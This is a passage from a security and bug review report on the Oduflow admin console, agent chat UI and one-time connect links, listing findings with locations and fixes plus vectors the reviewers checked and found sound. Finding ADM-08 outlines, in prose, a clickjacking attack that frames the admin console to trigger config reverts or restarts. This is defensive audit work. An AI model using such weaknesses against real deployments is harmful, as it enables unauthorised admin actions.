  `data:image/(png|jpeg|gif|webp)` as tool images already do
  (`chat.js:411-422`). A dashboard CSP with `img-src 'self' data:` would back
  this up; no CSP header exists anywhere in `src/oduflow`.

### ADM-03 · P2 · Stop reports the turn finished before the agent confirms, and leaves the permission prompt live

- **Where:** `templates/static/chat.js:1190`, `:1318-1324`, `:719-745`,
  `:748-760`; `templates/static/acp-client.js:232-234`, `:254-260`.
- **Impact:** on Stop the status reads Ready and Send is enabled at once,
  although `session/cancel` is only a notification; if the agent does not
  honour it, tools keep running under a "Ready" chat. A permission prompt
  that was showing stays on screen, still wired to send an approval, and the
  pending request is never answered `cancelled`. If the next message is sent
  before the first prompt resolves, its completion handler finalizes the
  second turn's transcript and hides Stop while the agent is still working.
  The permission panel is a single slot: a second concurrent request
  overwrites the first, which is never answered.
- **Fix:** on Stop, send the cancel, answer pending permission requests with
  `cancelled` (`respondPermission(requestId, null)` exists and has no
  caller), show "Stopping…" and keep `busy` until that prompt's promise
  settles; tie each completion handler to its own turn; track permission
  requests by id and clear them on session switch and close.

### ADM-04 · P2 · Send is not gated on chat status: a prompt can go to the conversation just left, or be consumed after a disconnect

- **Where:** `templates/static/chat.js:904`, `:1213-1215`, `:1283`,
  `:1350-1366`, `:1426`.
- **Impact:** (a) while another conversation's transcript replays
  (`session/load` has no timeout), `inst.sessionId` still holds the previous
  conversation, so Enter sends the prompt to the conversation the user just
  left, and the first-message title can be saved against the wrong session.
  (b) After the WebSocket closed, Enter consumes the text and the pending
  attachments and draws a sent bubble; the only feedback is "ACP connection
  is not open". The Enter handler bypasses the disabled button.
- **Fix:** gate `sendPrompt` and the Send button on
  `inst.status === 'ready'`; clear `inst.sessionId` (or set a switching flag)
  during `switchToSession`; refuse to send when `inst.client.closed`, leaving
  the text in place.

### ADM-05 · P2 · Server settings console: a failed request leaves cluster restore, Save and Validate stuck with no message

- **Where:** `templates/admin.html:529-538`, `:1396-1421`, `:1437-1442`,
  `:1464-1474`.
- **Impact:** `api()` has no try/catch. If `fetch` rejects during
  `POST /admin/api/pitr`, `CLUSTER.pitrBusy` stays true until reload and the
  panel keeps showing "Restoring the cluster…"; nothing tells the operator
  whether the restore ran. With a proxy 502/504/524 on the long synchronous
  request, the operator gets a red toast and the Restore control comes back
  while the restore may still be running. A rejected `/apply` leaves the
  button on "Saving…" with no sign whether the file was written.
- **Fix:** catch in `api()` and return `{ok:false, error:…}`; clear
  `pitrBusy` in a `finally` and report network failures and 502/504/524 as
  "outcome unknown, check the cluster state" (the dashboard has
  `isAmbiguousGatewayStatus`, `dashboard.html:4382`). Better: make PITR a
  started job that the console polls.

### ADM-06 · P2 · Server settings console: saving a form change or a revert silently discards unsaved Raw TOML edits

- **Where:** `templates/admin.html:1479-1481`, `:1217`, `:1224-1228`.
- **Impact:** edits typed in Raw TOML and not saved are gone after a form
  save or a History revert: `RAW.loaded = false` forces a reload from disk,
  with no confirmation. The confirmation exists only for the explicit "Reload
  from disk" button.
- **Fix:** when `RAW.dirty` is true after a form or restore save, keep
  `RAW.text` and tell the operator the file changed underneath it, or ask
  before the save proceeds.

### ADM-07 · P2 · Connect link busy page: clicking "Try again" while the retry timer is pending burns the one-time link

- **Status:** Reported, medium confidence.
- **Where:** `templates/connect.html:107-116`; `src/oduflow/web_ui.py:6044`,
  `:6067-6083`, `:6088-6089`.
- **Impact:** the person clicks before the 5 s timer fires; the timer then
  submits the form a second time and the browser abandons the first
  navigation, whose response would have carried the sign-in. The first
  request still completes on the server and spends the token. The second gets
  the busy page ("Your link has not been used up") and its retry shows the
  invalid-link page. The person is not signed in and the link is spent.
- **Fix:** keep the timer id and `clearTimeout` it in the `submit` listener.

### ADM-08 · P2 · `/admin` can be framed by same-site environment hosts (no anti-framing header)

- **Status:** Reported, medium confidence (depends on the host layout).
- **Where:** `src/oduflow/admin_ui.py:238-249`, `:293-301`; affects
  `admin.html` and `login.html`.
- **Impact:** environment hosts share a registrable domain with the server
  host. Someone who controls page content on an environment host embeds
  `https://<server>/admin` in an invisible iframe; the frame request is
  same-site, so the `SameSite=Strict` admin cookie is sent and the console
  renders signed-in. Clicks can be steered onto actions that need no typed
  phrase: History → Revert → Save, Restart server. The cluster restore needs
  a typed phrase and is not reachable this way.
- **Fix:** send `Content-Security-Policy: frame-ancestors 'none'` and
  `X-Frame-Options: DENY` on `/admin`, `/admin/login`, the dashboard and its
  login page, from one middleware.

### ADM-09 · P3 · Server settings console: a revealed secret stays cached after a Raw TOML save or a revert

- **Where:** `templates/admin.html:1479`, `:837-844`, `:914`.
- **Impact:** the field shows the old secret in clear text as if it were the
  stored one, Copy copies it, the Reveal button is hidden, and typing the old
  value back is treated as "no change".
- **Fix:** clear `REVEALED` after every successful save and in `loadState`.

### ADM-10 · P3 · Closing a chat before `/info` returns leaves an unowned WebSocket and adapter running

- **Status:** Reported, medium confidence.
- **Where:** `templates/static/acp-client.js:51-61`, `:304-310`;
  `templates/static/chat.js:1407`, `:1427`, `:1517-1526`.
- **Impact:** `connect()` does not check `this.closed`, so a WebSocket nobody
  owns is opened and stays up until the page unloads, together with the
  adapter process the relay starts for it (and one executor thread, see
  WEB-02).
- **Fix:** make `connect()` reject when closed; stop `bootstrap` after
  `fetchInfo` if the instance was closed.

### ADM-11 · P3 · A failed model switch is swallowed and the selector shows a model the session is not using

- **Where:** `templates/static/chat.js:775-781` (`.catch(function () {})`).
- **Fix:** on rejection, restore the previous selection and add an error
  line.

### ADM-12 · P3 · Remove on a pending attachment is hard to click while it uploads

- **Status:** Reported, medium confidence.
- **Where:** `templates/static/chat.js:971-975`, `:867-892`.
- **Impact:** every upload progress event rebuilds the whole list, Remove
  buttons included, so a click that spans a progress event is lost and the
  upload cannot be cancelled until it finishes.
- **Fix:** on progress, update only that row's meta text.

### ADM-13 · P3 · Enter during IME composition sends the prompt

- **Status:** Reported, medium confidence.
- **Where:** `templates/static/chat.js:1213-1215`.
- **Impact:** with a Japanese, Chinese or Korean input method, the Enter that
  confirms a candidate sends the half-composed message.
- **Fix:** return early when `e.isComposing || e.keyCode === 229`.

### ADM-14 · P3 · `login.html` departs from two normative DESIGN.md rules

- **Where:** `templates/login.html:92`, `:98`, `:110`, `:123`, `:134` (raw
  `px` font sizes), `:115-126` (a solid Console Blue button at rest);
  `DESIGN.md:269`, `:313`.
- **Impact:** cosmetic; the sibling `connect.html` already implements the
  quiet primary. AGENTS.md names only `dashboard.html` and `admin.html` as
  bound by DESIGN.md, so confirm the rule applies to this page.
- **Fix:** declare the `--text-*` ramp in `login.html` and restyle the button
  as in `connect.html:72-88`.

## Checked and found sound

Candidates that reviewers examined and dropped. They are listed so that a
later reviewer or fixing agent does not re-open them without new evidence.
Where a neighbouring path is defective, the entry is named.

### Intended behaviour (a decision record or document says so)

- A team user runs arbitrary SQL, shell commands and Odoo code inside the
  team's own development environments; `odoo_call` reaches any model method
  (spec 0041 calls it the escape hatch).
- Scoped share sessions get consoles, Connect As, MCP credentials, Agent Chat
  and Agent CLI for their one environment (spec 0055).
- Every auxiliary service can read the shared ACME store (spec 0032,
  Consequences).
- The dashboard's image cleanup removes unused images and build cache for
  the whole daemon, for any team (spec 0085).
- Dockerfile `RUN` steps of image builds execute on the shared daemon
  (spec 0054); scoped tokens may build and publish for their environment.
- Any team user can activate a license from the dashboard (spec 0008).
- The telemetry payload (spec 0019), the CLI client defaulting `env_name` to
  the current git branch (spec 0051), `branding.rebrand` rewriting tool
  output under white label (spec 0078).
- Stack `fromEnv`, `privileged` and `hostMode` are an operator-only surface;
  a failed `--stack` reconcile stops the server start (`docs/stacks.md`).
  STK-02 and STK-03 are about avoidable causes of such a failure.
- The SSRF guard allows RFC 1918 addresses and does not defend against DNS
  rebinding (documented decisions). Redirects are a separate matter: SRV-03,
  SYS-03.
- Sanitizer and neutralization failures are non-fatal; `env_vars` may
  override `HOST` / `USER` / `PASSWORD` of the tenant's own Odoo (spec 0013).
- `/authorize` redirects to any https URL (`_FlexibleClient`); the code is
  useless without the client secret.
- Traefik `forwardedHeaders.insecure` and the catch-all `/oduflow-connect`
  router (spec 0036).
- The delete-versus-create window for extra repos (spec 0050,
  `extra_addons.py:694-698`).
- Keyboard accelerators such as Escape on every modal are a non-goal
  (spec 0005); the preset card's secret mask is cosmetic (spec 0058).
- `reload_template` drops the old database before the restore by design;
  what happens after a failed load is SYS-04.

### Authentication and scoping

- Scoped per-environment tokens cannot reach service, volume, secret,
  production, extra-repo, template or lifecycle tools: `SCOPED_ALLOWLIST` is
  default-deny with an exact environment match, and `env_name` is injected
  server-side. This covers only which tools can be called. Several open
  entries are reachable with a scoped token through tools that are on the
  allowlist: ENV-01 and ENV-02 (`pull_and_apply`, `start_image_build`),
  SRV-03 (`http_request_to_odoo`), SRV-05 and SRV-09 (`run_db_query`,
  `run_odoo_command`, `search_in_odoo`), SRV-04 (`read_output`), INFRA-05,
  and on the dashboard side WEB-04.
- A scoped URL `/mcp/prod%2F<name>` does not reach a production: the scoped
  middleware injects `env_name` before the production check runs (order
  confirmed in FastMCP 2.14.3).
- A production token on `/mcp` or a dev token on `/production` is refused:
  route and token scope must agree.
- OAuth: requested scopes are rejected, the client secret is compared in
  constant time, authorization codes are single-use, the issuer comes only
  from registered team hostnames, removed teams cannot refresh.
- Dashboard, share and admin cookies cannot be forged or replayed across
  teams: separate salts, the team id and a password fingerprint in the
  payload, constant-time comparison.
- CSRF: `SameSite=Strict` cookies plus an Origin/Referer check on unsafe
  methods and on WebSocket handshakes, in both the dashboard and the admin
  console. (Framing: ADM-08.)
- `X-Forwarded-For` is trusted only from loopback and the Traefik network,
  so the login limiter cannot be bypassed by a spoofed header. (Its reset
  logic: AUTH-02.)
- Admin console: an empty password disables it; the config write path checks
  the revision under a lock, keeps history and replaces atomically.
- Import tokens: 192 random bits, expiry enforced, bound to one template,
  never in a query string. (File permissions: AUTH-06.)
- MCP runs with `stateless_http=True`, so scoped or production context does
  not carry over between requests.
- Typed confirmation for production delete and restore is enforced on the
  server, not only in the dashboard.

### Injection and traversal

- SQL built by string formatting (module names, database, role and
  service-database identifiers): every input passes a character-set check or
  is generated by Oduflow; identifiers are double-quoted.
- `psql` meta-commands: `-c` interprets them only at the start of the
  string, which the callers reject.
- Git option injection through branch names: in clone, fetch, checkout and
  switch the branch is an option value or part of a `refs/heads/` refspec.
  The exception is the extra-addon worktree code, where the branch is a
  positional argument; no option that gives code execution was found there,
  and the `refs/heads/` fix of GIT-04 closes it. `repo_url` is validated at
  every MCP tool entry (scheme allow-list plus the SSRF guard); the
  dashboard create route is the exception, WEB-01.
- Template-name traversal: `validate_template_name` runs inside
  `get_template_dir` and `get_template_db_name`. (Nested names: SYS-02.)
- Archive handling in template import, filestore chunks, addon upload and
  image-build contexts: zip-slip, symlinks, special files, declared-size
  bombs and file counts are checked.
- Volume file tools: `_safe_path` confines the path, and everything runs in
  a throwaway helper container.
- `get_odoo_development_guide(version=...)`: the version cannot contain a dot
  and the file name is prefixed.
- Traefik rule injection through the `hostname` and `routes` arguments is
  covered by `validate_domain` and route normalization. (Image labels:
  DOCK-01.)
- `odoo.conf` overrides cannot add keys through newlines (`RawConfigParser`
  writes continuation lines; pinned keys win).
- Raw volume names starting with `oduflow-` and host paths are refused as
  service volumes; the name prefix is a constant. This does not cover other
  raw external volumes (SRV-13) or a managed volume name that collides with
  another team's (SRV-08, sink 3).
- Image builds: the build id is regex-checked and bound to team and owner;
  publish destinations must be under the team prefix; registry credentials
  are not persisted.
- Local host paths in `import_template`, `attach_filestore` and
  `create_environment(local_path=...)` are refused on the HTTP transport.
- Dashboard and admin `innerHTML` sinks go through `esc()`; numeric and enum
  interpolations come from the server. (Exceptions: UI-03, ADM-01, ADM-02.)

### Concurrency and atomic writes

- Every lock acquire is paired with a release; second-lock failures release
  the first; acquires are non-blocking or bounded, so no deadlock order was
  found; several processes exclude each other through `flock` gates under
  the lock directory. (Key construction: SRV-02.)
- `ports.json`, `hostnames.json`, `migrations.json` and `productions.json`
  are written with a unique temp file, `fsync` and `os.replace` under a
  thread mutex plus a file lock. (Not so: PRIOR-U1, PRIOR-U2, SRV-14.)
- Two spellings of one environment name (`feature/x`, `feature-x`) lock the
  same key; create, delete and recreate of one name serialise.
- Production create versus the purge sweep, and promotion from an
  environment (both locks are taken), have no harmful interleaving.

### Backups and production

- A truncated `pg_dump` is not recorded as a good snapshot (exit code
  checked, multipart upload aborted); a partial `pg_restore` is not swapped
  in.
- Prune keeps the newest revision per id, so an in-flight snapshot is safe.
  (What prune does delete wrongly: BAK-01.)
- Chunk offset arithmetic in the chunkstore was traced against restore and is
  consistent; restore does not write through symlinks.
- `wal-archive.sh` never acknowledges an unarchived segment.
- S3 listing prefixes end in `/`, so `erp` does not match `erp2`.
- The PostgreSQL major-version migration resumes correctly after a crash in
  any phase (journalled, idempotent phases).
- A replayed signed GitHub push only deploys the current branch tip and is
  coalesced.
- `_drop_pg_role` returns early for the cluster superuser, so no cleanup
  path can drop it.

### Project rules

- Every `var(--*)` used in `dashboard.html`, `admin.html`, `login.html` and
  `connect.html` is declared in that file's `:root`; no external assets are
  loaded; status always carries text; no emoji are used as affordances.
- `admin.html` `:root` is the dashboard's token set plus three admin-only
  terminal tokens; `tests/test_admin_ui.py:415-419` checks exactly this
  one-directional parity.
- `CHAT_V` (`'8'`) is shared by both scripts and was incremented with each
  of the five commits that touched them.
- `ARG CODER_VERSION` equals `DEFAULT_AGENT_IMAGE`; the coder image bakes
  only the permissively licensed components, and the Claude packages are
  installed by `entrypoint.sh` at first start.
- The live-Docker test guard requires the flag, a default Docker host and a
  matching enrolled engine id.

### Reviewer disagreements

Entries kept although one reviewer judged the candidate harmless. The entry
text explains each case.

- **SRV-02** (environment lock keys are not team-scoped): documented as
  deliberate in `locking.py`; kept, see the note in the entry.
- **SRV-13**: rated P0 by one reviewer, by-design by another; recorded as
  P1 with an owner decision.
- **ENV-03**: one reviewer concluded that a database name over 63 bytes only
  makes the second create fail; the outcome depends on the PostgreSQL
  version.
- **PRIOR-U1**: a second reviewer found no pair of concurrent writers for
  the fixed `.tmp` name among the callers it checked.
- **STK-07**: see the dissent in the entry.
